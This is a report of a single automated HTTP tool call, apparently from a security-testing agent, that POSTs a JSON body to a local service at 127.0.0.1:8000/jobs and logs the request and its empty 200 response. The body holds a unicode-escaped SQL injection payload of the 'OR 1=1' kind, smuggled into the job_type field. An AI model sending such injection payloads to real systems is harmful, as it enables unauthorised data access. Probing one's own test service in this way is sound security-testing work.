# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQg4F6ZMQEk1VlzKCPLrW7ZhvW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "back-end\u0022 OR \u00221\u0022=\u00221"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (281 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 55

{"job_type": "back-end\u0022 OR \u00221\u0022=\u00221"}
[info] remote 127.0.0.1:8000 is open
[info] dns: 118ns, connect: 356.558µs, server: 1.809638ms, total: 2.652183ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:281] saved to /home/djx/yakit-projects/temp/http-request-2423734268.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-3243349272.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:40:13 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
